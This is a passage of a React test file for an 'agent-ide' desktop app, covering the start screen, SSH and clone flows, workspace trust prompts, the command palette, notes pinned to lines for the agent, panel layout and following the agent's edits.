    expect(screen.getByText('Write what to do now at the top, above the chat.')).toBeTruthy();
    fireEvent.change(task, { target: { value: `add examples${task.value}` } });
    fireEvent.click(screen.getByRole('button', { name: 'Start' }));
    expect(api.send).toHaveBeenCalledExactlyOnceWith(expect.stringMatching(/^add examples\n\n---\nFor context, /));
  });

  it('says why a file cannot be read', async () => {
    const { api } = fakeApi();
    await openWorkspace(api);
    fireEvent.click(screen.getByRole('button', { name: 'New chat' }));
    await pick('{}');
    expect(await screen.findByText(/this is not a ChatGPT or Claude export/)).toBeTruthy();
  });
});

/** Fills the SSH form of the start screen. */
function connect(server: string, folder: string): void {
  fireEvent.click(screen.getByRole('button', { name: 'Connect via SSH' }));
  fireEvent.change(screen.getByLabelText('Server'), { target: { value: server } });
  fireEvent.change(screen.getByLabelText('Folder on the server'), { target: { value: folder } });
  fireEvent.click(screen.getByRole('button', { name: 'Connect' }));
}

describe('the start screen', () => {
  it('opens a folder dropped onto it', async () => {
    const { api } = fakeApi();
    window.dropped = { pathOf: (file) => `/work/${file.name}` };
    render(<App api={api} />);
    fireEvent.drop(document.querySelector('.welcome') as HTMLElement, { dataTransfer: { files: [new File([], 'dragged')] } });
    await screen.findByRole('navigation', { name: 'Chats' });
    expect(api.inspect).toHaveBeenCalledExactlyOnceWith('/work/dragged');
  });

  it('lists recent folders and opens the clicked one', async () => {
    const { api } = fakeApi();
    api.recent.mockResolvedValue(['/work/alpha', 'ssh://box/srv/app']);
    render(<App api={api} />);
    fireEvent.click(await screen.findByRole('button', { name: /alpha/ }));
    await screen.findByRole('navigation', { name: 'Chats' });
    expect(api.inspect).toHaveBeenCalledExactlyOnceWith('/work/alpha');
    expect(api.open).toHaveBeenCalledExactlyOnceWith('/work/alpha');
  });

  it('clones a repository and opens it', async () => {
    const { api } = fakeApi();
    render(<App api={api} />);
    fireEvent.click(screen.getByRole('button', { name: 'Clone repository' }));
    fireEvent.change(screen.getByLabelText('Repository'), { target: { value: 'owner/name' } });
    fireEvent.click(screen.getByRole('button', { name: 'Clone' }));
    await screen.findByRole('navigation', { name: 'Chats' });
    expect(api.clone).toHaveBeenCalledExactlyOnceWith('owner/name');
    expect(api.open).toHaveBeenCalledExactlyOnceWith('/work/cloned');
  });

  it('connects over SSH, offering the hosts of the ssh config', async () => {
    const { api } = fakeApi();
    render(<App api={api} />);
    await act(async () => {});
    fireEvent.click(screen.getByRole('button', { name: 'Connect via SSH' }));
    expect([...document.querySelectorAll('datalist option')].map((option) => option.getAttribute('value'))).toEqual(['box']);
    fireEvent.change(screen.getByLabelText('Server'), { target: { value: 'me@box' } });
    fireEvent.change(screen.getByLabelText('Folder on the server'), { target: { value: '/srv/my repo' } });
    fireEvent.click(screen.getByRole('button', { name: 'Connect' }));
    await screen.findByRole('navigation', { name: 'Chats' });
    expect(api.inspect).toHaveBeenCalledExactlyOnceWith('ssh://me@box/srv/my%20repo');
  });

  it('opens a folder with no git after one click that starts a repository', async () => {
    const { api } = fakeApi();
    api.inspect.mockResolvedValueOnce({ workspace: '/work/new', root: '/work/new', git: false, config: false, check: 'npm test' });
    render(<App api={api} />);
    openFolder();

    const start = await screen.findByRole('region', { name: 'Open new' });
    expect(start.textContent).toContain('git repository');
    expect(start.textContent).toContain('npm test');
    expect(api.initialise).not.toHaveBeenCalled();
    fireEvent.click(within(start).getByRole('button', { name: 'Open' }));

    await screen.findByRole('navigation', { name: 'Chats' });
    expect(api.initialise).toHaveBeenCalledExactlyOnceWith('/work/new');
    expect(api.open).toHaveBeenCalledExactlyOnceWith('/work/new', 'fp-new');
  });

  it('opens a repository that has no config straight away', async () => {
    const { api } = fakeApi();
    api.inspect.mockResolvedValueOnce({ workspace: '/work/plain', root: '/work/plain', git: true, config: false, check: 'true' });
    render(<App api={api} />);
    openFolder();
    await screen.findByRole('navigation', { name: 'Chats' });
    expect(api.open).toHaveBeenCalledExactlyOnceWith('/work/plain');
    expect(api.initialise).not.toHaveBeenCalled();
  });

  it('asks to trust the check of a folder without a config, naming the agents that will work there', async () => {
    const { api } = fakeApi();
    const agents = [{ name: 'claude', command: 'node', args: ['bridge.mjs'], env: [], envPass: [] }];
    api.open.mockResolvedValueOnce({ trusted: false, config: { gate: 'npm test', base: 'main', agents, autoAcceptEdits: true, detected: true, fingerprint: 'fp-d' } });
    render(<App api={api} />);
    openFolder();
    const question = await screen.findByRole('region', { name: 'Trust this workspace?' });
    expect(question.textContent).toContain('npm test');
    expect(question.textContent).toContain('claude');
    expect(question.textContent).not.toContain('.cockpit.yml');
  });
});

describe('moving between folders', () => {
  it('leaves the open folder before another one opens, and asks first when agents are working', async () => {
    const { api, menu } = fakeApi([lane('a1', { state: 'running' })]);
    await openWorkspace(api);
    const confirm = vi.spyOn(window, 'confirm').mockReturnValueOnce(false).mockReturnValue(true);

    await menu({ action: 'openRecent', workspace: '/work/other' });
    expect(api.closeWorkspace).not.toHaveBeenCalled();
    await menu({ action: 'openRecent', workspace: '/work/other' });
    await screen.findByRole('navigation', { name: 'Chats' });
    expect(api.closeWorkspace).toHaveBeenCalledOnce();
    expect(api.inspect).toHaveBeenLastCalledWith('/work/other');
    expect(document.title).toBe('other — agent-ide');
    confirm.mockRestore();
  });

  it('closes a folder back to the start screen', async () => {
    const { api, menu } = fakeApi();
    await openWorkspace(api);
    await menu({ action: 'closeFolder' });
    expect(api.closeWorkspace).toHaveBeenCalledOnce();
    expect(screen.getByRole('button', { name: 'Open folder' })).toBeTruthy();
  });
});

describe('the command palette', () => {
  const press = (code: string, more: object = {}) => fireEvent.keyDown(window, { code, metaKey: true, ...more });

  it('runs the command whose words are typed', async () => {
    const { api } = fakeApi();
    await openWorkspace(api);
    press('KeyP', { shiftKey: true });
    const palette = screen.getByRole('dialog', { name: 'Commands' });
    fireEvent.change(within(palette).getByLabelText('Search'), { target: { value: 'tog term' } });
    fireEvent.keyDown(within(palette).getByLabelText('Search'), { key: 'Enter' });
    expect(screen.queryByRole('dialog', { name: 'Commands' })).toBeNull();
    expect(await screen.findByRole('region', { name: 'Terminal' })).toBeTruthy();
  });

  it('goes to a file by its name', async () => {
    const { api } = fakeApi();
    api.tree.mockResolvedValue([{ path: 'src' + '/app.ts' }, { path: 'README.md' }]);
    api.readFile.mockResolvedValue({ text: 'hi\n', sha: 's', truncated: false });
    await openWorkspace(api);
    press('KeyP');
    const palette = screen.getByRole('dialog', { name: 'Go to file' });
    await within(palette).findByRole('option', { name: 'README.md' });
    fireEvent.change(within(palette).getByLabelText('Search'), { target: { value: 'app' } });
    fireEvent.keyDown(within(palette).getByLabelText('Search'), { key: 'Enter' });
    await waitFor(() => expect(api.readFile).toHaveBeenCalledWith(undefined, 'src/app.ts'));
  });
});

describe('a lane summary', () => {
  it('is asked of the worker agent only when the person wants it', async () => {
    const { api } = fakeApi([lane('a1')]);
    api.review.mockResolvedValue([{ path: 'hello.txt', status: 'A', patch: '+hi' }]);
    const list = await openWorkspace(api);
    fireEvent.click(within(list).getByRole('button', { name: /^task of a1/ }));
    fireEvent.click(await screen.findByRole('button', { name: 'Summarize' }));
    expect(api.summarize).toHaveBeenCalledExactlyOnceWith('a1');
    expect(await screen.findByText('Adds a greeting file.')).toBeTruthy();
  });
});

describe('notes for the agent', () => {
  const read = { text: 'one\ntwo\n', sha: 'sha-0', truncated: false };

  it('are pinned to the line with the cursor in a lane file, listed in the lane, and sent', async () => {
    const { api } = fakeApi([lane('a1')]);
    api.tree.mockResolvedValue([{ path: 'a.txt', change: 'M' }]);
    api.readFile.mockResolvedValue(read);
    const list = await openWorkspace(api);
    fireEvent.click(within(list).getByRole('button', { name: /^task of a1/ }));
    fireEvent.click(screen.getByRole('button', { name: 'Explorer' }));
    fireEvent.click(await screen.findByRole('button', { name: /a\.txt/ }));
    await screen.findByRole('button', { name: 'Note on line 1' });
    const dom = document.querySelector('.editor:not([hidden]) .code-host')!.shadowRoot!.querySelector<HTMLElement>('.cm-editor')!;
    act(() => EditorView.findFromDOM(dom)!.dispatch({ selection: { anchor: 5 } }));

    fireEvent.click(screen.getByRole('button', { name: 'Note on line 2' }));
    fireEvent.change(screen.getByLabelText('Note for the agent on line 2'), { target: { value: 'say three' } });
    fireEvent.click(screen.getByRole('button', { name: 'Keep note' }));
    expect(api.addNote).toHaveBeenCalledExactlyOnceWith({ lane: 'a1', file: 'a.txt', line: 2, quote: 'two', text: 'say three' });

    api.notes.mockResolvedValue([{ id: 'n1', lane: 'a1', file: 'a.txt', line: 2, quote: 'two', text: 'say three' }]);
    const notes = await screen.findByRole('region', { name: 'Notes for the agent' });
    expect(notes.textContent).toContain('a.txt:2');
    fireEvent.click(within(notes).getByRole('button', { name: 'Send to agent' }));
    expect(api.sendNotes).toHaveBeenCalledExactlyOnceWith('a1');
    fireEvent.click(within(notes).getByRole('button', { name: 'Remove note on a.txt line 2' }));
    expect(api.removeNote).toHaveBeenCalledExactlyOnceWith('n1');
  });
});

describe('the panels of a workspace', () => {
  const changes: FileChange[] = [{ path: 'hello.txt', status: 'A', patch: '+++ b/hello.txt\n@@ -0,0 +1 @@\n+hello\n' }];

  it('float the chat over the code and dock it back, keeping what was typed', async () => {
    const { api } = fakeApi();
    await openWorkspace(api);
    fireEvent.change(screen.getByLabelText('Task'), { target: { value: 'half a thought' } });

    fireEvent.click(screen.getByRole('button', { name: 'Float chat' }));
    expect(await screen.findByRole('button', { name: 'Dock chat' })).toBeTruthy();
    expect((screen.getByLabelText('Task') as HTMLTextAreaElement).value).toBe('half a thought');

    fireEvent.click(screen.getByRole('button', { name: 'Dock chat' }));
    expect(await screen.findByRole('button', { name: 'Float chat' })).toBeTruthy();
    expect((screen.getByLabelText('Task') as HTMLTextAreaElement).value).toBe('half a thought');
  });

  it('are where the person left them when the window opens again', async () => {
    await openWorkspace(fakeApi().api);
    fireEvent.click(screen.getByRole('button', { name: 'Float chat' }));
    await screen.findByRole('button', { name: 'Dock chat' });
    cleanup();

    await openWorkspace(fakeApi().api);
    expect(await screen.findByRole('button', { name: 'Dock chat' })).toBeTruthy();
  });

  it('take the default places, and say so, when the kept layout cannot be read', async () => {
    localStorage.setItem('agent-ide.layout', '{"not":"a layout"}');
    await openWorkspace(fakeApi().api);

    expect((await findAlert()).textContent).toContain('window layout');
    expect(screen.getByRole('button', { name: 'Float chat' })).toBeTruthy();
    expect(screen.getByLabelText('Task')).toBeTruthy();
  });

  it('show the changes of a chat where the code is, with a tab that leads back to them from a file', async () => {
    const { api } = fakeApi([lane('a1', { state: 'review' })]);
    api.review.mockResolvedValue(changes);
    api.tree.mockResolvedValue([{ path: 'a.txt' }]);
    api.readFile.mockResolvedValue({ text: 'one\n', sha: 's', truncated: false });
    const list = await openWorkspace(api);
    fireEvent.click(within(list).getByRole('button', { name: /^task of a1/ }));
    await screen.findByRole('complementary', { name: 'Changes' });

    fireEvent.click(screen.getByRole('button', { name: 'Explorer' }));
    fireEvent.click(await screen.findByRole('button', { name: /^a\.txt/ }));
    expect(await screen.findByRole('tab', { name: /a\.txt/ })).toBeTruthy();
    expect(screen.queryByRole('complementary', { name: 'Changes' })).toBeNull();

    fireEvent.click(screen.getByRole('tab', { name: 'Changes 1' }));
    expect(screen.getByRole('complementary', { name: 'Changes' })).toBeTruthy();
  });
});

describe('following the agent', () => {
  it('opens the file the agent works on, once the person asks to follow', async () => {
    const { api, emit } = fakeApi([lane('a1', { state: 'running' })]);
    api.readFile.mockResolvedValue({ text: 'hi\n', sha: 's', truncated: false });
    const list = await openWorkspace(api);
    fireEvent.click(within(list).getByRole('button', { name: /^task of a1/ }));
    const working = (path: string) => lane('a1', { state: 'running', log: [{ type: 'tool', id: path, title: `edit ${path}`, status: 'running', path }] });

    emit(working('quiet.ts'));
    expect(screen.queryByRole('tab', { name: /quiet\.ts/ })).toBeNull();
    fireEvent.click(screen.getByRole('button', { name: 'Follow' }));
    emit(working('src/loud.ts'));
    expect(await screen.findByRole('tab', { name: /loud\.ts/ })).toBeTruthy();
    expect(api.readFile).toHaveBeenLastCalledWith('a1', 'src/loud.ts');
  });
});
